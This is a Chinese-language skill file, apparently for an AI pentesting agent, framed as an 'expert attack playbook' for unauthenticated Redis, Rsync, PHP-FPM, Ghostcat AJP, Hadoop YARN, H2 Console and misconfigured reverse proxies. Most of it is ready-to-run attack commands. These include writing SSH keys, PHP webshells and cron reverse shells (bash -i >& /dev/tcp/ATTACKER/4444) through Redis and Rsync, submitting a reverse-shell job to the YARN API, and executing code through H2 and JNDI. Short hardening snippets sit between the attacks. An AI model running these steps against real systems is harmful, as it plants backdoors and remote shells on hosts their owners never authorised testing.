---
name: unauthorized-access-common-services
description: >-
  常见服务未授权访问——Redis、Rsync、PHP-FPM、AJP/Ghostcat、HadoopYARN、H2 Console 等管理接口无认证暴露时用。
category: system
layer: technique
tags: [technique, system, unauthorized, access, common]
---

# 技能：常见服务的未授权访问——专家攻击剧本

> **加载判据**：利用未认证或弱认证管理服务的专家技术。

## 1. 发现——端口扫描

```bash
job_start(command="nmap -sV -p 6379,873,9000,8009,8088,8082,1099,9200,5984,2375,27017,11211 TARGET", name="service-triage")   # RAPIER: 后台扫描，job_output 取结果

# 关键端口：
# 6379  — Redis
# 873   — Rsync
# 9000  — PHP-FPM (FastCGI)
# 8009  — AJP (Tomcat Ghostcat)
# 8088  — Hadoop YARN ResourceManager
# 8082  — H2 Console (or embedded in Spring Boot)
# 1099  — Java RMI Registry
# 9200  — Elasticsearch
# 5984  — CouchDB
# 2375  — Docker API
# 27017 — MongoDB
# 11211 — Memcached
```## 2. Redis（端口 6379）

### 检测

```bash
redis-cli -h TARGET ping
# 响应：PONG = 确认未授权访问

redis-cli -h TARGET INFO server
# 返回 Redis 版本、操作系统、配置
```

### 写入 SSH authorized_keys

```bash
# 生成密钥对：
ssh-keygen -t rsa -f redis_rsa

# 将公钥写入 Redis，然后转储到 authorized_keys：
cat redis_rsa.pub | redis-cli -h TARGET -x set ssh_key
redis-cli -h TARGET config set dir /root/.ssh
redis-cli -h TARGET config set dbfilename authorized_keys
redis-cli -h TARGET save

# 连接：
ssh -i redis_rsa root@TARGET
```

### 写入 crontab（反弹 shell）

```bash
redis-cli -h TARGET
> set x "\n\n*/1 * * * * bash -i >& /dev/tcp/ATTACKER/4444 0>&1\n\n"
> config set dir /var/spool/cron/
> config set dbfilename root
> save
```

### 写入 webshell

```bash
redis-cli -h TARGET
> set webshell "<?php system($_GET['cmd']); ?>"
> config set dir /var/www/html/
> config set dbfilename shell.php
> save
# 访问：http://TARGET/shell.php?cmd=id
```

### 主从复制 RCE

使用 `redis-rogue-server` 利用主从复制加载恶意 `.so` 模块：

```bash
python3 redis-rogue-server.py --rhost TARGET --lhost ATTACKER
# 通过 SLAVEOF → MODULE LOAD → system.exec 加载模块
```

### 加固

```
requirepass STRONG_PASSWORD
bind 127.0.0.1
protected-mode yes
rename-command CONFIG ""
rename-command FLUSHALL ""
```## 3. Rsync（端口 873）

### 检测

```bash
rsync TARGET::
# 若允许匿名访问则列出可用模块（共享）

rsync -av TARGET::MODULE_NAME /tmp/loot/
# 下载整个模块内容
```

### 利用——写入 crontab

```bash
# 创建反弹 shell 的 cron：
echo '*/1 * * * * bash -i >& /dev/tcp/ATTACKER/4444 0>&1' > /tmp/evil_cron

# 上传到目标的 crontab（若可写模块映射到 /etc/ 或类似目录）：
rsync -av /tmp/evil_cron TARGET::MODULE/cron.d/backdoor
```

### 加固

```
# /etc/rsyncd.conf：
auth users = rsync_user
secrets file = /etc/rsyncd.secrets
list = no
hosts allow = 10.0.0.0/8
read only = yes
```## 4. PHP-FPM / FastCGI（端口 9000）

### 机制

PHP-FPM 监听 FastCGI 请求。若暴露到网络（而非 Unix socket），攻击者可发送精心构造的 FastCGI 包来执行任意 PHP 代码。

### 利用

```bash
# 使用 fcgi_exp 或类似工具：
python3 fpm.py TARGET 9000 /var/www/html/index.php -c "<?php system('id'); ?>"

# FastCGI 请求中的关键参数：
# SCRIPT_FILENAME = 任意已存在 .php 文件的路径
# PHP_VALUE = "auto_prepend_file = php://input"（将 POST body 作为 PHP 代码注入）
# PHP_ADMIN_VALUE = "allow_url_include = On"
```

### 利用所需的关键 FastCGI 环境变量

```text
SCRIPT_FILENAME = /var/www/html/index.php   # 必须指向已存在的 .php 文件
PHP_VALUE = auto_prepend_file = php://input  # 将 POST body 作为 PHP 代码注入
PHP_ADMIN_VALUE = allow_url_include = On     # 启用远程包含
```

### 通过 SSRF（gopher）

```
gopher://TARGET:9000/_%01%01%00%01%00%08%00%00%00%01%00%00%00%00%00%00...
# 编码后的 FastCGI 包
# 工具：Gopherus 生成 gopher:// URL
python3 gopherus.py --exploit fastcgi
```

### 加固

```ini
; php-fpm.conf——仅绑定到 socket：
listen = /var/run/php-fpm.sock
; 若必须用 TCP，则限制：
listen.allowed_clients = 127.0.0.1
```## 5. Ghostcat——AJP（端口 8009）——CVE-2020-1938

### 机制

Apache JServ Protocol（AJP）用于反向代理与 Tomcat 之间。AJP 信任所有传入数据——直接连接的攻击者可设置 `javax.servlet.include.request_uri` 来读取 webapp 目录中的任意文件。

### 文件读取

```bash
# 使用 ajpShooter 或类似工具：
python3 ajpShooter.py TARGET 8009 /WEB-INF/web.xml read

# 读取 webapp 根目录内的任意文件：
# /WEB-INF/web.xml          — 部署描述符
# /WEB-INF/classes/*.class  — 已编译的 Java 类
# /WEB-INF/lib/*.jar        — 库 JAR
```

### 文件包含 → RCE

若存在文件上传（如伪装成图片的 JSP），AJP 可将其作为 JSP 包含：

```bash
python3 ajpShooter.py TARGET 8009 /uploaded_avatar.txt eval
# 若文件包含 JSP 代码，就会被执行
```

### 加固

```xml
<!-- server.xml——禁用 AJP 或添加 secret： -->
<Connector port="8009" protocol="AJP/1.3" secretRequired="true" secret="STRONG_SECRET"/>
<!-- 或直接移除 AJP 连接器 -->
```## 6. Hadoop YARN ResourceManager（端口 8088）

### 检测

```bash
curl http://TARGET:8088/cluster
# 若可访问 → 未授权的 YARN ResourceManager UI
```

### 通过提交应用实现 RCE

```bash
# 提交一个执行命令的 MapReduce 应用：
curl -s -X POST http://TARGET:8088/ws/v1/cluster/apps/new-application
# 返回：{"application-id":"application_xxx_0001"}

curl -s -X POST http://TARGET:8088/ws/v1/cluster/apps \
  -H "Content-Type: application/json" \
  -d '{
    "application-id": "application_xxx_0001",
    "application-name": "test",
    "am-container-spec": {
      "commands": {"command": "/bin/bash -i >& /dev/tcp/ATTACKER/4444 0>&1"}
    },
    "application-type": "YARN"
  }'
```

### 加固

启用 Kerberos 认证；限制对管理端口的网络访问。
## 7. H2 数据库控制台

### 检测

Spring Boot 应用常通过以下配置启用 H2 Console：
```
spring.h2.console.enabled=true
spring.h2.console.settings.web-allow-others=true
```

访问：`http://TARGET:PORT/h2-console`

### 通过连接字符串实现 JNDI 注入

在 H2 Console 登录表单中，JDBC URL 字段接受 JNDI。

**BeanFactory + EL 绕过**（适用于 Java 8u252+）：

```text
# 登录表单中的 JDBC URL：
javax.naming.InitialContext

# LDAP 响应属性：
javaClassName: javax.el.ELProcessor
javaFactory: org.apache.naming.factory.BeanFactory
forceString: x=eval
x: Runtime.getRuntime().exec("id")
```

完整 JNDI/BeanFactory 利用流程另见 [jndi-injection](../jndi-injection/SKILL.md)。

### 通过 RUNSCRIPT 实现 RCE

```sql
CREATE ALIAS EXEC AS 'String shellexec(String cmd) throws java.io.IOException { Runtime.getRuntime().exec(cmd); return "ok"; }';
CALL EXEC('id');
```## 8. 快速参考

```text
# Redis——检查认证：
redis-cli -h TARGET ping

# Redis——写入 webshell：
SET x "<?php system($_GET['c']);?>"
CONFIG SET dir /var/www/html/
CONFIG SET dbfilename shell.php
SAVE

# Rsync——列出模块：
rsync TARGET::

# Ghostcat——读取 web.xml：
python3 ajpShooter.py TARGET 8009 /WEB-INF/web.xml read

# YARN——提交 RCE 作业：
curl -X POST http://TARGET:8088/ws/v1/cluster/apps/new-application

# H2——通过 alias 实现 RCE：
CREATE ALIAS EXEC AS '...Runtime.exec...'; CALL EXEC('id');
```## 9. 反向代理配置错误

### Nginx 差一斜杠路径遍历

```nginx
# 易受攻击的配置：
location /static {
    alias /var/www/static/;
}
# 访问：/static../etc/passwd → 解析为 /var/www/etc/passwd
# location 缺少尾部斜杠导致路径遍历

# 修复：location /static/（尾部斜杠与 alias 匹配）
```

### Nginx 缺失 root location

```nginx
# 若未定义 root location 且使用了 alias：
# 攻击者可访问 nginx.conf 或其他服务器文件
GET /..%2f..%2fetc/nginx/nginx.conf HTTP/1.1
```

### X-Forwarded-For / X-Real-IP 信任

```
# 若后端信任这些头用于基于 IP 的认证：
GET /admin HTTP/1.1
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
True-Client-IP: 127.0.0.1

# 可能绕过管理面板的 IP 白名单
```

### Caddy 模板注入

```
# 启用了模板的 Caddy：
# 若用户输入进入 Caddy 模板渲染：
{{.Req.Host}}          → 信息泄露
{{readFile "/etc/passwd"}}  → 通过 Go 模板实现本地文件读取
# 这本质上是通过代理配置实现的 Go 模板注入
```

### 实用工具

- `yandex/gixy`——Nginx 配置分析器
- `Raelize/Kyubi`——反向代理配置错误扫描器
- `GerbenJavado/bypass-url-parser`——URL 解析器混淆测试器
